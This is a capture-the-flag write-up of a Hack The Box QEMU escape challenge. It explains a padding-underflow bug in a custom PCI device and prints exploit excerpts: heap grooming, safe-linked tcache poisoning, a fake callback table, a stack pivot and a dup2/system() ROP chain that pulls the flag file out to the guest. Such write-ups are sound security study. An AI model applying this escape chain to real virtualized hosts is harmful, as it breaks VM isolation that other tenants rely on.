---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-07-24
date_completed: 2026-07-24
tags:
  - htb
  - challenge
---

# NFTDRM

## Overview

**Category:** pwn
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-07-24

> [!note] Challenge Scenario
> This is a hypervisor escape challenge, dealing with a custom PCI device called NFTDRM. You begin as the root user in a VM, and your goal is to breakout of the hypervisor to retrieve the flag.
>
> The guest runs as root and can map the custom device's BAR through `/dev/mem`. The objective is to turn a bug in the host-side QEMU device into host code execution and then recover a flag whose name and file type are deliberately unspecified.
>
> The final implementation is `tasks/hackthebox/nftdrm/exploit.c` (v23). It includes the PCI/DMA setup, ECDH and AES protocol, adaptive grooming, both safe-linked tcache poisons, the fake callback table, and the output-transport ROP chain. This writeup shows the critical excerpts rather than reproducing the roughly 1,200-line exploit.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### Zero-length PKCS#7 underflow

The in-place branch of `handle_encrypted()` decrypts at the current write cursor and subtracts the reported padding:

```c
memcpy(&curr->buf[curr_w_off], buffer, size);
aes_decrypt(aes, (uint8_t *)&curr->buf[curr_w_off], size);
padding = verify_PKCS7_padding((uint8_t *)&curr->buf[curr_w_off], size);
if (!padding)
    return false;
curr->w_off += size;
curr->w_off -= padding;
```

An encrypted size of zero passes both the range and block-alignment checks. `verify_PKCS7_padding(buf, 0)` sets `padding_block = buf - 1`; if that preceding byte is between 1 and 16, it returns the byte without checking a block because the loop's lower-bound condition is false immediately. Consequently, every zero-length request subtracts a byte controlled by the prior queue contents from signed `w_off`.

The exploit first writes `0x10` followed by fifteen `0x01` bytes. Fifteen zero-size operations walk `w_off` from 16 to 1, and the final operation subtracts `0x10`, producing `w_off = -15`:

```c
static int do_underflow(void) {
    uint8_t d[16];
    d[0] = 0x10;
    memset(d + 1, 0x01, 15);
    if (!do_enc(d, 16)) return 0;
    for (int i = 0; i < 15; i++) do_d0();
    return do_d0();                 /* 1 - 0x10 = -15 */
}
```

Because `buf` begins at offset 32, an encrypted block written at `buf-15` overlaps the end of the node header. It controls the high byte of `size`, both signed offsets, and subsequent buffer data. Setting `r_off` near `-32768` and `w_off` near `32767` converts decrypted reads into a broad OOB disclosure. Setting a forged small `size` and a selected `w_off` similarly makes encrypted writes cross node boundaries.

### Queue behavior used as an allocator primitive

Decryption starts at `head->prev`, the oldest node. Once `r_off == w_off`, a non-final node is unlinked and freed. An exact-length read ends as soon as its requested byte count is satisfied, so the next node remains untouched. This made it possible to:

1. widen one node into a scanner;
2. read its OOB interval and linked-list metadata;
3. retire that scanner exactly;
4. preserve a fresh neighboring node with intact `owner`, offsets, and contents.

The `owner` field points to `dev->main_queue`. From the recovered source layout, the exploit derives the device object as:

```text
dev = leaked_owner - 0xbb0
```

All heap and PIE addresses used by the final exploit come from the vulnerable queue itself; `/proc/<qemu-pid>/mem` was used only during local debugging.

## Exploitation

### Device and queue layout

The device exposes commands for ECDH exchange, AES-key loading, encrypted queue writes, decrypted queue reads, queue reload, and initialization. The remote launcher enables the custom PCI device and forwards host TCP port 1337 to the guest:

```sh
qemu-system-x86_64 \
    -nographic -nodefaults \
    -netdev user,id=net,hostfwd=tcp:0.0.0.0:1337-:1337 \
    -device e1000,netdev=net -serial stdio \
    -device nftdrm -m 256
```

The important host structures are:

```text
buffer_node_t
  +0x00  prev      (8)
  +0x08  next      (8)
  +0x10  size      (int16_t)
  +0x12  r_off     (int16_t)
  +0x14  w_off     (int16_t)
  +0x18  owner     (8)
  +0x20  buf[]


dec_queue_t
  +0x00  count     (uint16_t)
  +0x02  max       (uint16_t, initialized to 0x1000)
  +0x08  head      (8)
```

New node allocations are rounded to powers of two with a minimum allocation of 256 bytes. The initial allocation is 4096 bytes, leaving `4096 - 32 = 4064` bytes in `buf`.

### Reliable cross-size grooming

The first design relied on adjacent 4096-byte nodes. That was unstable. Rolling 256-byte pairs, including three-slot variants, worked locally but remotely cycled among distant regions in the same allocator bin.

The reliable strategy uses fresh 512, 1024, 2048, and 4096 allocation classes. For each class, scanner `S` stays live while nodes `A`, `B`, and `C` are allocated. Retiring `S`, `A`, and then `B` leaks the addresses and leaves intact `C` as the sole queue node while `B -> A` occupies that class's tcache. The exploit checks that `B/C` satisfies all signed-offset and payload-length constraints before accepting it.

```c
static const uint16_t data_len[] = {240, 496, 1008, 2032};
static const uint16_t node_size[] = {480, 992, 2016, 4064};

/* ...allocate and widen A, allocate and widen B, then allocate C... */

int64_t off = (int64_t)slot_b - (int64_t)(slot_c + 32);
int delta = (0xe0 - (off & 0xff)) & 0xff;
if (delta < 8) delta += 256;

/* Accept only if both poison directions fit int16_t and bounded writes. */
```

This specifically defeats remote same-bin cycling. v22/v23 can use the legal, fresh 512-class `B/C` pair when the checks pass, as happened in the final remote runs.

### Two-stage safe-linked tcache poisoning

glibc 2.34 protects tcache forward pointers as:

```c
#define PROTECT_PTR(pos, ptr) (((uint64_t)(pos) >> 12) ^ (uint64_t)(ptr))
```

The OOB write knows both the freed entry address and target address, so safe-linking does not prevent poisoning.

### Stage 1: leak the original MemoryRegion

The first target is `dev + 0x850`. Popping the legitimate tcache entry and then the forged entry creates a queue node over the device object. A bounded read from that fake node discloses the original `MemoryRegion` window, including `MR.ops`:

```c
uint64_t target_leak = dev + 0x850;
uint64_t encoded_fd = PROTECT_PTR(freed_entry, target_leak);

uint64_t leaked_ops = *(uint64_t *)(mr_window + 216);
uint64_t qbase = leaked_ops - 0xd15fe0;
```

The expected low-page alignment and exact `qbase + 0xd15fe0` relation validate the QEMU PIE leak.

### Stage 2: patch `MR.ops`

After rebuilding a two-entry tcache state, the second poison targets `dev + 0x8c0`. Its controlled payload begins at `dev + 0x8e0`, so payload offset 216 lands exactly on `dev + 0x9b8`, the `MR.ops` pointer. The allocation copies back the leaked window and modifies only that pointer:

```c
uint64_t target_final = dev + 0x8c0;
uint64_t encoded_fd2 = PROTECT_PTR(second_entry, target_final);

memcpy(final_data, mr_window, poison_data);
memcpy(final_data + 216, &fake_ops, 8);  /* dev + 0x9b8 */
```

### Fake MemoryRegionOps and host ROP

A minimal table with only a callback pointer was insufficient. The controlled heap node therefore contains a clone of the fields QEMU needs during dispatch:

```c
uint64_t original_read = qbase + 0x401010;
uint64_t pivot         = qbase + 0x4e1253;
uint32_t endianness    = 2;                    /* native */
uint64_t access_1_8    = 0x0000000800000001;


memcpy(payload + 320, &original_read, 8);      /* ops->read */
memcpy(payload + 328, &pivot, 8);              /* ops->write */
memcpy(payload + 352, &endianness, 4);
memcpy(payload + 360, &access_1_8, 8);         /* valid 1..8 */
memcpy(payload + 384, &access_1_8, 8);         /* impl 1..8 */
```

The working pivot at `qbase + 0x4e1253` is:

```asm
push rdx
pop  rsp
mov  dword ptr [rax+0xc], edx
add  rsp, 8
ret
```

At callback dispatch, `rdx` contains the attacker-selected MMIO value and `rax` points into writable controlled state. Writing the ROP address to MMIO offset 8 therefore pivots onto the heap chain. The earlier `qbase + 0x70ea0` candidate was rejected after mapping inspection: it is non-executable data, not a gadget.

The central host symbols are:

```text
system@plt = qbase + 0x2d4ad0
dup2@plt   = qbase + 0x2d4cf0
pivot      = qbase + 0x4e1253
```

### Solving output transport

Obtaining host execution was not enough. QEMU's host stdout and stderr did not reliably reach the guest netcat client. Remote outbound DNS/HTTP callbacks were also blocked, and local OAST events only proved the chain in the local harness. Writes to fixed descriptors 13 or 14 were not portable because descriptor allocation differed remotely.

The hostfwd listener and accepted socket are created with `CLOEXEC`, so a shell started by `system()` cannot simply inherit the socket. v23 solves both descriptor discovery and `CLOEXEC` by calling `dup2(fd, 1)` for likely descriptors 11 through 15 in ascending order before calling `system()`:

```c
for (uint64_t fd = 11; fd <= 15; fd++) {
    chain[n++] = pop_rdi; chain[n++] = fd;
    chain[n++] = pop_rsi; chain[n++] = 1;
    chain[n++] = dup2_plt;
}
chain[n++] = pop_rdi; chain[n++] = command_address;
chain[n++] = system_plt;
```

An invalid `dup2` leaves the current stdout unchanged. In ascending order, the accepted hostfwd socket, normally allocated just after the listener, becomes the last valid source duplicated onto fd 1. The duplicate is not close-on-exec and therefore survives `system()` launching the shell. `local-run-v23-dup2-net-client.log` validated the full nested path by returning host directory listings to the guest-side TCP client, and the same strategy worked remotely. OAST was no longer required.

### Final extraction

The first remote v23 command listed the likely host directories through duplicated stdout. It revealed:

```text
/home/nftdrm/ape_flag.png  36,373 bytes
```

A second v23 payload changed only the host command:

```sh
base64 -w0 /home/nftdrm/ape_flag.png >&1
```

Decoding the response produced `ape_flag.png`, a 658x338 RGBA PNG with SHA-256:

```text
a0f22a59ed1563bde9f5a1eee43bd0403205ab19e8380b8c266c9ef13ad429e7
```

Rendering the image and checking it with OCR recovered the user-confirmed flag. A QEMU SIGSEGV after the one-shot ROP chain returns is expected: there is no restoration frame, but the command output is transmitted before the crash.

### Failed assumptions and pivots

- The local `/flag_test` and its test marker belonged only to the harness; neither was the challenge flag.
- Host QEMU stderr did not directly reach the guest TCP client.
- Fixed inherited descriptors such as 13 or 14 were not portable between local and remote wrappers.
- OAST was useful for local validation, but remote egress produced no callback and was not required after the ascending `dup2` transport.
- Large 4096-node adjacency and rolling same-class 256 grooming were allocator-dependent; fresh cross-size classes removed that dependency.

### Reproduction references

- Final exploit: `tasks/hackthebox/nftdrm/exploit.c`
- Vulnerable queue: `tasks/hackthebox/nftdrm/pwn_nftdrm/src/decrypt_store.c`
- Device implementation: `tasks/hackthebox/nftdrm/pwn_nftdrm/src/nftdrm_dev.c`
- Local transport proof: `tasks/hackthebox/nftdrm/local-run-v23-dup2-net-client.log`
- Remote listing: `tasks/hackthebox/nftdrm/remote-run-v23-dup2.log`
- Remote image transfer: `tasks/hackthebox/nftdrm/remote-run-v23-flag-b64.log`
- Recovered image: `tasks/hackthebox/nftdrm/ape_flag.png`

> [!info] Tools Used
>
> - `python3`
> - `netcat`
> - `gcc`
> - `gdb`

## Flag

`HTB{...}`
